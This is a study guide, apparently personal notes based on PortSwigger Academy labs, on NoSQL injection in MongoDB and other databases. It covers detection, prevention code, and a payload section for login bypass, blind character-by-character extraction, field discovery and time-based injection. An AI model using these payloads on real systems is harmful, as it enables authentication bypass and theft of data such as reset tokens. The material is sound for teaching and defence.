# NoSQL injection

[Back to index](../README.md) | Source: PortSwigger Web Security Academy, *NoSQL injection*

Placeholders: `TARGET` is the vulnerable site and `VICTIM` is another user. The examples are for MongoDB, the most common case.

## Description

NoSQL databases store documents, key-value pairs, columns or graphs, each one with its own query language. If user input changes the query, the attacker can bypass login, read or modify data, cause denial of service or, in some cases, run code.

| Type | How it works | Example |
| --- | --- | --- |
| Syntax injection | You break out of a string, as in SQL | `fizzy'\|\|'1'=='1` |
| Operator injection | You send an object with an operator instead of a value | `{"$ne":"x"}` |

**MongoDB operators to remember**

| Operator | Meaning |
| --- | --- |
| `$ne` | Not equal to |
| `$in` | Matches one of a list |
| `$regex` | Matches a regular expression |
| `$where` | Evaluates JavaScript |

## How to detect it

**Syntax**

1. Send a string of special characters and compare with the normal response:

```text
'"`{
;$Foo}
$Foo \xYZ
```

URL-encoded version: `'%22%60%7b%0d%0a%3b%24Foo%7d%0d%0a%24Foo%20%5cxYZ%00`

2. Test characters one by one. If `'` fails and `\'` does not, the quote is part of the syntax.
3. Concatenation: `Gifts'+'` should return the same as `Gifts`.
4. Compare a false and a true condition: `' && 0 && 'x` and `' && 1 && 'x`.

**Operators**

1. In JSON, replace the value with `{"$ne":"invalid"}`.
2. In a URL or form, use `username[$ne]=invalid`.
3. If that does not work, change `GET` to `POST`, set `Content-Type: application/json` and send JSON. The Content Type Converter extension does it for you.

Take care with conditions that are always true: the same value may reach a delete or update query.

## How to fix or prevent it

1. **Force the type** of each input. If you expect a string, reject objects.
2. Use the driver's parameterized queries instead of building strings.
3. Allowlist the accepted characters and **keys**, so operators cannot get in.
4. Avoid `$where` and `mapReduce` with user data, or disable server-side JavaScript (`security.javascriptEnabled: false`). `$where` is deprecated since MongoDB 8.0, but it still works.

Vulnerable:

```javascript
db.collection('users').findOne({ username: req.body.username, password: req.body.password });
```

Fixed:

```javascript
const { username, password } = req.body;
if (typeof username !== 'string' || typeof password !== 'string') return res.sendStatus(400);
const user = await db.collection('users').findOne({ username: { $eq: username } });
if (!user || !(await bcrypt.compare(password, user.passwordHash))) return res.sendStatus(401);
```

## Techniques and payloads

Remember to URL-encode these payloads in Burp (`Ctrl+U`), especially `&&`.

### 1. Show hidden data with syntax injection

**When:** a filter builds an expression such as `this.category == 'VALUE'`.

**Identify:** `'` causes a JavaScript error, and `Gifts'+'` does not.

```text
/filter?category=Gifts'||1||'
/filter?category=Gifts'||'1'=='1
/filter?category=Gifts'%00
```

The null byte can cut the rest of the query, including restrictions such as `released == 1`.

Lab: Detecting NoSQL injection (Apprentice)

### 2. Bypass login with operators

**When:** the login accepts JSON.

**Identify:** `{"$ne":""}` as username logs you in with your own password.

```json
{"username":{"$regex":"admin.*"},"password":{"$ne":""}}
```

```json
{"username":{"$in":["admin","administrator","superadmin"]},"password":{"$ne":""}}
```

If you use `$ne` in both fields and get an error, the query probably returned several users. Narrow down the username.

Lab: Exploiting NoSQL operator injection to bypass authentication (Apprentice)

### 3. Extract data character by character

**When:** the query uses `$where` and the response differs for true and false.

**Identify:** `VICTIM' && '1'=='1` shows the user, and `VICTIM' && '1'=='2` does not.

```text
VICTIM' && this.password.length < 30 || 'a'=='b
VICTIM' && this.password[§0§]=='§a§
```

Cluster bomb attack: position and character. To find out the character set first: `this.password.match(/\d/)`.

Does a field exist? Compare it with one you know and one you invent:

```text
VICTIM' && this.password!='
VICTIM' && this.username!='
VICTIM' && this.foo!='
```

Lab: Exploiting NoSQL injection to extract data (Practitioner)

### 4. Discover unknown fields

**When:** operators work and you do not know the document's structure.

**Identify:** adding `$where` as one more key changes the response depending on whether it is `0` or `1`.

```json
{"username":"VICTIM","password":{"$ne":"x"},"$where":"0"}
{"username":"VICTIM","password":{"$ne":"x"},"$where":"1"}
```

Get the name of each field, changing the index of `keys`:

```json
{"username":"VICTIM","password":{"$ne":"x"},"$where":"Object.keys(this)[1].match('^.{§0§}§a§.*')"}
```

Then its value:

```json
{"username":"VICTIM","password":{"$ne":"x"},"$where":"this.FIELD.match('^.{§0§}§a§.*')"}
```

This can reveal fields that appear only at certain moments, such as a password reset token.

Lab: Exploiting NoSQL operator injection to extract unknown fields (Practitioner)

### 5. Extract without JavaScript

**When:** `$where` is not available, but `$regex` is. In the theory, without a dedicated lab.

```json
{"username":"admin","password":{"$regex":"^a.*"}}
```

### 6. Time-based injection

**When:** the response never changes. In the theory, without a dedicated lab.

```json
{"$where":"sleep(5000)"}
```

```text
admin'+function(x){if(x.password[0]==="a"){sleep(5000)};}(this)+'
```

## Beyond the Academy

Additions that do not come from the Academy.

### More useful operators

```json
{"username":{"$gt":""}}
{"username":{"$exists":true}}
{"username":{"$nin":["admin","test"]}}
{"$or":[{"username":"admin"},{"username":"root"}]}
```

`$nin` helps enumerate users one by one, excluding those you already know. `$or` is not a field operator: it goes at the level of the filter's keys, or inside another logical operator. You need to control those keys, not only the value of one field.

### Express turns brackets into objects

With the `qs` parser, the string `user[$ne]=x` becomes `{user: {$ne: 'x'}}`. That is why operator injection can also work in URLs and forms. Express 4 uses `qs` for the query string by default. Express 5 uses a simple parser that leaves `user[$ne]` as a plain key, unless the application sets `query parser` to `extended`. JSON bodies are not affected by this change.

### Mongoose

Look in the source for `sanitizeFilter`, `strictQuery`, and filters built directly from `req.query` or `req.body`. Check the version too, because CVE-2024-53900 and its incomplete fix, CVE-2025-23061, allowed injection through `$where` in the `match` option of `populate()`.

### Other databases

```text
Redis:          line breaks (%0d%0a) in values used to build commands
Neo4j:          ' OR 1=1 //          (Cypher)
Elasticsearch:  * or user:admin OR _exists_:password in query_string
CouchDB:        {"selector":{"_id":{"$gt":null}}}
```

### Passwords in hashes

If passwords are stored correctly, extracting them gives you only a hash. Look for reset tokens, API keys and session tokens, which are usually in plain text.

### Tools

`NoSQLMap` automates part of the work, but Intruder with `$regex` is usually enough and generates less traffic.

## Review questions

Self-check questions on the causes, limits and defences of this topic. Click one to see its answer.

<details>
<summary>How does operator injection differ from SQL injection?</summary>

SQL injection changes the text of a query. Operator injection changes its structure: an object such as `{"$ne": ""}` arrives where a string was expected, and no special character needs escaping. That is why checking the type is the key defence.

</details>

<details>
<summary>Does <code>{"$ne": ""}</code> bypass a login that stores hashed passwords?</summary>

Normally not. The application finds the user and compares the hash in its own code, so the operator never reaches the comparison. An operator in the username field can still select an account, and `$regex` may extract other fields, such as a reset token.

</details>

<details>
<summary>Does moving from Express 4 to Express 5 fix operator injection?</summary>

Only in part. The default query string parser no longer converts `user[$ne]=x` into an object. JSON bodies still accept nested objects, and so do forms if the `extended` option is on. The application has to validate types in every input.

</details>

<details>
<summary>If server-side JavaScript is disabled, is data extraction still possible?</summary>

Yes. `$regex` is a query operator and does not need JavaScript. If the response differs between a match and no match, `^a`, `^b` and so on reveal a value one character at a time. Disabling JavaScript removes `$where`, not the injection.

</details>
